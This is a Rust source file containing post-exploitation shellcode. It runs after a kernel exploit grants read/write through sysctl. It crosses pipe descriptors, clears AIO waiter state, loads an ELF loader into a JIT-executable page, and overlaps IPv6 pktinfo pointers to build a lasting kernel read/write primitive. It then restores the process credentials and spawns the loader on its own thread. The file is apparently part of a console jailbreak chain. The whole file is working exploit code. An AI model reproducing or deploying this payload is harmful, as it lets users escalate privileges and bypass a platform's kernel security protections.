//! Post-escalation shellcode: direct elfldr load, no kexp.
//!
//! Rust port of post_esc_nkexp.c. Runs after relapse grants sysctl-based
//! kernel R/W. Creates crossed pipes, cleans up AIO state, parses elfldr.elf
//! into a JIT page, sets up IPv6 socket R/W for elfldr, and calls elfldr's
//! entry directly.

use core::ptr;

type SysctlFn = unsafe extern "C" fn(*const i32, u32, *mut u8, *mut u64, *const u8, u64) -> i32;
type Pipe2Fn = unsafe extern "C" fn(*mut i32, i32) -> i32;
type CloseFn = unsafe extern "C" fn(i32) -> i32;
type AioCancelFn = unsafe extern "C" fn(*mut u32, i32, *mut u32) -> i32;
type MemcpyFn = unsafe extern "C" fn(*mut u8, *const u8, u64) -> *mut u8;
type SocketFn = unsafe extern "C" fn(i32, i32, i32) -> i32;
type SetsockoptFn = unsafe extern "C" fn(i32, i32, i32, *const u8, i32) -> i32;
type JitshmFn = unsafe extern "C" fn(*const u8, u64, i32) -> i32;
type MmapFn = unsafe extern "C" fn(*mut u8, u64, i32, i32, i32, u64) -> *mut u8;
type PthreadCreateFn = unsafe extern "C" fn(*mut u64, *mut u8, *mut u8, *mut u8) -> i32;
type PthreadJoinFn = unsafe extern "C" fn(u64, *mut *mut u8) -> i32;

const FDS: u64 = 0x30;
const PAGE_SIZE: u64 = 0x4000;

const AF_INET6: i32 = 28;
const SOCK_DGRAM: i32 = 2;
const IPPROTO_IPV6: i32 = 41;
const IPV6_2292PKTOPTIONS: i32 = 25;
const IPV6_PKTINFO: i32 = 46;
const IPV6_TCLASS: i32 = 61;

#[repr(C)]
struct ElfldrArgs {
    dlsym: *mut u8,
    rwpipe: *mut i32,
    rwpair: *mut i32,
    pipe_f_data: u64,
    kernel_data_base: u64,
    payloadout: *mut i32,
}

// ELF64 structure byte offsets (avoids packed struct field references)
mod elf {
    pub const EH_ENTRY: usize = 0x18;
    pub const EH_PHOFF: usize = 0x20;
    pub const EH_SHOFF: usize = 0x28;
    pub const EH_PHNUM: usize = 0x38;
    pub const EH_SHNUM: usize = 0x3C;

    pub const PH_SIZE: usize = 56;
    pub const PH_TYPE: usize = 0x00;
    pub const PH_OFFSET: usize = 0x08;
    pub const PH_VADDR: usize = 0x10;
    pub const PH_FILESZ: usize = 0x20;
    pub const PH_MEMSZ: usize = 0x28;

    pub const SH_SIZE_STRIDE: usize = 64;
    pub const SH_TYPE: usize = 0x04;
    pub const SH_OFFSET: usize = 0x18;
    pub const SH_SIZE: usize = 0x20;

    pub const RE_SIZE: usize = 24;
    pub const RE_OFFSET: usize = 0x00;
    pub const RE_INFO: usize = 0x08;
    pub const RE_ADDEND: usize = 0x10;
}

unsafe fn rd<T: Copy>(base: *const u8, off: usize) -> T {
    ptr::read_unaligned(base.add(off) as *const T)
}

unsafe fn wr<T>(base: *mut u8, off: usize, val: T) {
    ptr::write_unaligned(base.add(off) as *mut T, val);
}

/// Sysctl-based kernel R/W context — bundles the common parameters so each
/// call doesn't pass 7 args.
struct SysctlRw {
    f: SysctlFn,
    mw: *const i32,
    wl: u32,
    mr: *const i32,
    rl: u32,
    mo: *const i32,
    ol: u32,
}

impl SysctlRw {
    unsafe fn sethi(&self, h: u32, chi: &mut u32) {
        if h == *chi {
            return;
        }
        let mut v = h;
        (self.f)(
            self.mo,
            self.ol,
            ptr::null_mut(),
            ptr::null_mut(),
            &mut v as *mut u32 as *const u8,
            4,
        );
        *chi = h;
    }

    unsafe fn kr32(&self, lo: u32) -> u32 {
        let mut v = lo;
        (self.f)(
            self.mw,
            self.wl,
            ptr::null_mut(),
            ptr::null_mut(),
            &mut v as *mut u32 as *const u8,
            4,
        );
        let mut out: u32 = 0;
        let mut len: u64 = 4;
        (self.f)(
            self.mr,
            self.rl,
            &mut out as *mut u32 as *mut u8,
            &mut len,
            ptr::null(),
            0,
        );
        out
    }

    unsafe fn kr64(&self, addr: u64, chi: &mut u32) -> u64 {
        self.sethi((addr >> 32) as u32, chi);
        let lo = self.kr32(addr as u32);
        let hi = self.kr32((addr + 4) as u32);
        lo as u64 | ((hi as u64) << 32)
    }

    unsafe fn kw32(&self, addr: u64, value: u32, chi: &mut u32) {
        self.sethi((addr >> 32) as u32, chi);
        let mut lo = addr as u32;
        (self.f)(
            self.mw,
            self.wl,
            ptr::null_mut(),
            ptr::null_mut(),
            &mut lo as *mut u32 as *const u8,
            4,
        );
        let mut val = value;
        (self.f)(
            self.mr,
            self.rl,
            ptr::null_mut(),
            ptr::null_mut(),
            &mut val as *mut u32 as *const u8,
            4,
        );
    }

    unsafe fn kw64(&self, addr: u64, value: u64, chi: &mut u32) {
        self.kw32(addr, value as u32, chi);
        self.kw32(addr + 4, (value >> 32) as u32, chi);
    }
}

// ELF loader

unsafe fn load_elfldr_elf(
    elf_ptr: *mut u8,
    _elf_size: u32,
    jitshm_create: JitshmFn,
    mmap_fn: MmapFn,
    mcpy: MemcpyFn,
    out_entry: *mut u64,
) -> u64 {
    let e = elf_ptr as *const u8;
    let phoff: u64 = rd(e, elf::EH_PHOFF);
    let shoff: u64 = rd(e, elf::EH_SHOFF);
    let phnum: u16 = rd(e, elf::EH_PHNUM);
    let shnum: u16 = rd(e, elf::EH_SHNUM);
    let entry: u64 = rd(e, elf::EH_ENTRY);

    let mut min_va: u64 = u64::MAX;
    let mut max_va: u64 = 0;
    for i in 0..phnum as usize {
        let p = e.add(phoff as usize + i * elf::PH_SIZE);
        let ptype: u32 = rd(p, elf::PH_TYPE);
        if ptype != 1 {
            continue;
        }
        let vaddr: u64 = rd(p, elf::PH_VADDR);
        let memsz: u64 = rd(p, elf::PH_MEMSZ);
        if vaddr < min_va {
            min_va = vaddr;
        }
        let end = vaddr + memsz;
        if end > max_va {
            max_va = end;
        }
    }
    min_va &= !(PAGE_SIZE - 1);
    max_va = (max_va + PAGE_SIZE - 1) & !(PAGE_SIZE - 1);
    let total = max_va - min_va;

    let empty: u8 = 0;
    let jit_fd = jitshm_create(&empty, total, 7);
    if jit_fd < 0 {
        return 0;
    }
    let jit_base = mmap_fn(ptr::null_mut(), total, 7, 1, jit_fd, 0) as u64;
    if jit_base == 0 || jit_base == u64::MAX {
        return 0;
    }

    for i in 0..phnum as usize {
        let p = e.add(phoff as usize + i * elf::PH_SIZE);
        let ptype: u32 = rd(p, elf::PH_TYPE);
        let filesz: u64 = rd(p, elf::PH_FILESZ);
        if ptype != 1 || filesz == 0 {
            continue;
        }
        let vaddr: u64 = rd(p, elf::PH_VADDR);
        let offset: u64 = rd(p, elf::PH_OFFSET);
        mcpy(
            (jit_base + vaddr - min_va) as *mut u8,
            elf_ptr.add(offset as usize),
            filesz,
        );
    }

    for i in 0..shnum as usize {
        let s = e.add(shoff as usize + i * elf::SH_SIZE_STRIDE);
        let stype: u32 = rd(s, elf::SH_TYPE);
        if stype != 4 {
            continue;
        }
        let s_offset: u64 = rd(s, elf::SH_OFFSET);
        let s_size: u64 = rd(s, elf::SH_SIZE);
        let cnt = s_size / elf::RE_SIZE as u64;
        for j in 0..cnt as usize {
            let r = e.add(s_offset as usize + j * elf::RE_SIZE);
            let r_info: u64 = rd(r, elf::RE_INFO);
            let r_offset: u64 = rd(r, elf::RE_OFFSET);
            let r_addend: i64 = rd(r, elf::RE_ADDEND);
            if (r_info & 0xFFFFFFFF) == 8 {
                let dst = (jit_base + r_offset - min_va) as *mut u64;
                ptr::write_unaligned(dst, jit_base.wrapping_add(r_addend as u64) - min_va);
            }
        }
    }

    *out_entry = jit_base + entry - min_va;
    jit_base
}

/// Post-escalation mega shellcode entry point.
///
/// # Safety
///
/// `args` must point to a valid mega3 args struct with the layout documented
/// in post_esc_nkexp.c. All function pointers in the struct must be valid.
#[no_mangle]
pub unsafe extern "C" fn mega3(args: *mut u8) -> i32 {
    let a = args;

    let rw = SysctlRw {
        f: rd(a, 0x00),
        mw: a.add(0x20) as *const i32,
        wl: rd(a, 0x50),
        mr: a.add(0x30) as *const i32,
        rl: rd(a, 0x54),
        mo: a.add(0x40) as *const i32,
        ol: rd(a, 0x58),
    };
    let p2: Pipe2Fn = rd(a, 0x08);
    let cl: CloseFn = rd(a, 0x10);
    let ac: AioCancelFn = rd(a, 0x18);
    let fdp: u64 = rd(a, 0x60);
    let fproc: u64 = rd(a, 0x68);
    let aio_off: u32 = rd(a, 0x70);
    let w_off: u32 = rd(a, 0x74);
    let okind: u32 = rd(a, 0x78);
    let nids: u32 = rd(a, 0xC8);
    let nfds: u32 = rd(a, 0xCC);

    let mcpy: MemcpyFn = rd(a, 0xD0);
    let elfldr_staging: *mut u8 = rd::<u64>(a, 0xD8) as *mut u8;
    let elfldr_size: u32 = rd(a, 0xE0);
    let jitshm_create: JitshmFn = rd(a, 0xE8);
    let mmap_fn: MmapFn = rd(a, 0xF0);
    let kernel_data_base: u64 = rd(a, 0xF8);
    let fn_dlsym: *mut u8 = rd::<u64>(a, 0x100) as *mut u8;
    let lk_socket: SocketFn = rd(a, 0x148);
    let lk_setsockopt: SetsockoptFn = rd(a, 0x150);
    let pt_create: PthreadCreateFn = rd(a, 0x158);
    let pt_join: PthreadJoinFn = rd(a, 0x160);
    let ucred_addr: u64 = rd(a, 0x108);
    let orig_ucred = a.add(0x110) as *const u32;

    let ids = a.add(0x168) as *mut u32;
    let fds_arr = ids.add(nids as usize);
    let out = fds_arr.add(nfds as usize) as *mut u8;

    let mut chi_val: u32 = 0xFFFFFFFF;
    let chi = &mut chi_val;
    wr::<i32>(out, 0x30, -1);

    // ── Create + cross pipes ──
    let mut mp = [0i32; 2];
    let mut vp = [0i32; 2];
    if p2(mp.as_mut_ptr(), 0) != 0 {
        return -1;
    }
    if p2(vp.as_mut_ptr(), 0) != 0 {
        return -2;
    }
    wr::<i32>(out, 0x00, mp[0]);
    wr::<i32>(out, 0x04, mp[1]);
    wr::<i32>(out, 0x08, vp[0]);
    wr::<i32>(out, 0x0C, vp[1]);

    let fdt = rw.kr64(fdp, chi);
    let ofiles = fdt + 8;
    let mfp = rw.kr64(ofiles + mp[0] as u64 * FDS, chi);
    let mfd = rw.kr64(mfp, chi);
    let vfp = rw.kr64(ofiles + vp[0] as u64 * FDS, chi);
    let vfd = rw.kr64(vfp, chi);
    wr::<u64>(out, 0x10, mfd);
    wr::<u64>(out, 0x18, vfd);
    rw.kw32(mfd + 0x10, vfd as u32, chi);
    rw.kw32(mfd + 0x14, (vfd >> 32) as u32, chi);

    let pf = [mp[0], mp[1], vp[0], vp[1]];
    for &fd in &pf {
        let fp = rw.kr64(ofiles + fd as u64 * FDS, chi);
        rw.sethi(((fp + 0x28) >> 32) as u32, chi);
        let cnt = rw.kr32((fp + 0x28) as u32);
        rw.kw32(fp + 0x28, cnt + 1, chi);
    }

    // ── AIO waiter cleanup ──
    let at = rw.kr64(fproc + aio_off as u64, chi);
    let mut zeroed: i32 = 0;
    for i in 0..nids {
        let aid = *ids.add(i as usize);
        let bk = rw.kr64(at + ((aid % 0x2000) / 0x80) as u64 * 8, chi);
        if bk == 0 {
            continue;
        }
        let en = rw.kr64(bk + (aid % 0x80) as u64 * 0x30 + 0x10, chi);
        if en == 0 {
            continue;
        }
        let ba = rw.kr64(en + 0x10, chi);
        if ba == 0 {
            continue;
        }
        let w = rw.kr64(ba + w_off as u64, chi);
        if w != 0 {
            rw.kw32(ba + w_off as u64, 0, chi);
            rw.kw32(ba + w_off as u64 + 4, 0, chi);
            zeroed += 1;
        }
    }
    wr::<i32>(out, 0x20, zeroed);
    wr::<i32>(out, 0x24, ac(ids, nids as i32, ids));
    let mut closed: i32 = 0;
    for i in 0..nfds {
        cl(*fds_arr.add(i as usize) as i32);
        closed += 1;
    }
    wr::<i32>(out, 0x28, closed);

    // ── Create JIT page + load elfldr ELF ──
    let mut entry_addr: u64 = 0;
    if load_elfldr_elf(
        elfldr_staging,
        elfldr_size,
        jitshm_create,
        mmap_fn,
        mcpy,
        &mut entry_addr,
    ) == 0
    {
        wr::<i32>(out, 0x30, -10);
        return -10;
    }

    // ── IPv6 socket R/W pair for elfldr ──
    let mut rwpair = [0i32; 2];
    let mut rwpipe = [0i32; 2];

    rwpair[0] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if rwpair[0] < 0 {
        wr::<i32>(out, 0x30, -20);
        return -20;
    }

    let mut cmsg = [0u8; 24];
    ptr::write_volatile(&mut cmsg[0], 20);
    ptr::write_volatile(&mut cmsg[4], IPPROTO_IPV6 as u8);
    ptr::write_volatile(&mut cmsg[8], IPV6_TCLASS as u8);
    let cmsg_p = core::ptr::addr_of!(cmsg) as *const u8;
    let sr = lk_setsockopt(rwpair[0], IPPROTO_IPV6, IPV6_2292PKTOPTIONS, cmsg_p, 24);
    if sr != 0 {
        wr::<i32>(out, 0x2C, sr);
        wr::<i32>(out, 0x30, -22);
        return -22;
    }

    rwpair[1] = lk_socket(AF_INET6, SOCK_DGRAM, 0);
    if rwpair[1] < 0 {
        wr::<i32>(out, 0x30, -21);
        return -21;
    }

    let pktinfo = [0u8; 20];
    let pktinfo_p = core::ptr::addr_of!(pktinfo) as *const u8;
    let sr = lk_setsockopt(rwpair[1], IPPROTO_IPV6, IPV6_PKTINFO, pktinfo_p, 20);
    if sr != 0 {
        wr::<i32>(out, 0x2C, sr);
        wr::<i32>(out, 0x30, -23);
        return -23;
    }

    if p2(rwpipe.as_mut_ptr(), 0) != 0 {
        wr::<i32>(out, 0x30, -24);
        return -24;
    }

    // fhold on rwpair sockets
    for &fd in &rwpair {
        let fp = rw.kr64(ofiles + fd as u64 * FDS, chi);
        rw.sethi(((fp + 0x28) >> 32) as u32, chi);
        let cnt = rw.kr32((fp + 0x28) as u32);
        rw.kw32(fp + 0x28, cnt + 1, chi);
    }

    // ── Overlap pktinfo pointers ──
    let mut master_opts: u64 = 0;
    let mut victim_opts: u64 = 0;
    for (idx, &fd) in rwpair.iter().enumerate() {
        let fp = rw.kr64(ofiles + fd as u64 * FDS, chi);
        let so = rw.kr64(fp, chi);
        let pcb = rw.kr64(so + 0x18, chi);
        let opts = rw.kr64(pcb + 0x120, chi);
        if idx == 0 {
            master_opts = opts;
        } else {
            victim_opts = opts;
        }
    }
    rw.kw64(master_opts + 0x10, victim_opts + 0x10, chi);
    rw.kw32(master_opts + 0xC0, 0x13370000, chi);

    let rpipe_fp = rw.kr64(ofiles + rwpipe[0] as u64 * FDS, chi);
    let rpipe_f_data = rw.kr64(rpipe_fp, chi);

    // ── Spawn elfldr on its own thread ──
    let mut payloadout: i32 = 0;
    let mut elfldr_args = ElfldrArgs {
        dlsym: fn_dlsym,
        rwpipe: rwpipe.as_mut_ptr(),
        rwpair: rwpair.as_mut_ptr(),
        pipe_f_data: rpipe_f_data,
        kernel_data_base,
        payloadout: &mut payloadout,
    };
    let mut thread_handle: u64 = 0;
    let pcr = pt_create(
        &mut thread_handle,
        ptr::null_mut(),
        entry_addr as *mut u8,
        &mut elfldr_args as *mut ElfldrArgs as *mut u8,
    );
    if pcr != 0 {
        wr::<i32>(out, 0x2C, pcr);
        wr::<i32>(out, 0x30, -30);
        return -30;
    }

    // ── Restore ucred while elfldr runs on its thread ──
    kw32_ucred(&rw, ucred_addr, orig_ucred, chi);

    // ── OID restore (kills sysctl R/W) ──
    let ck: u64 = rd(a, 0x80);
    let ca: u64 = rd(a, 0x88);
    let sc = a.add(0x90) as *const u32;
    let bk2: u64 = rd(a, 0x98);
    let ba2: u64 = rd(a, 0xA0);
    let sb = a.add(0xA8) as *const u32;
    let ak: u64 = rd(a, 0xB0);
    let aa: u64 = rd(a, 0xB8);
    let sa = a.add(0xC0) as *const u32;

    rw.sethi((ck >> 32) as u32, chi);
    rw.kw32(ck, okind, chi);
    rw.kw32(ca, *sc.add(0), chi);
    rw.kw32(ca + 4, *sc.add(1), chi);
    rw.kw32(ck - 0x1C + 0x58, 0, chi);
    rw.kw32(ck - 0x1C + 0x5C, 0, chi);
    rw.kw32(bk2, okind, chi);
    rw.kw32(ba2, *sb.add(0), chi);
    rw.kw32(ba2 + 4, *sb.add(1), chi);
    rw.kw32(bk2 - 0x1C + 0x58, 0, chi);
    rw.kw32(bk2 - 0x1C + 0x5C, 0, chi);
    rw.kw32(ak, okind, chi);
    rw.kw32(aa, *sa.add(0), chi);
    rw.kw32(aa + 4, *sa.add(1), chi);
    rw.kw32(ak - 0x1C + 0x5C, 0, chi);

    // ── Wait for elfldr thread ──
    pt_join(thread_handle, ptr::null_mut());
    wr::<i32>(out, 0x2C, payloadout);
    wr::<i32>(out, 0x34, (thread_handle & 0xFFFFFFFF) as i32);

    wr::<i32>(out, 0x30, 0);
    0
}

unsafe fn kw32_ucred(rw: &SysctlRw, ucred_addr: u64, orig: *const u32, chi: &mut u32) {
    const OFFSETS: [u64; 13] = [
        0x04, 0x08, 0x0C, 0x10, 0x14, 0x18, 0x68, 0x6C, 0x60, 0x64, 0x30, 0x34, 0x80,
    ];
    for (i, &off) in OFFSETS.iter().enumerate() {
        rw.kw32(ucred_addr + off, *orig.add(i), chi);
    }
}
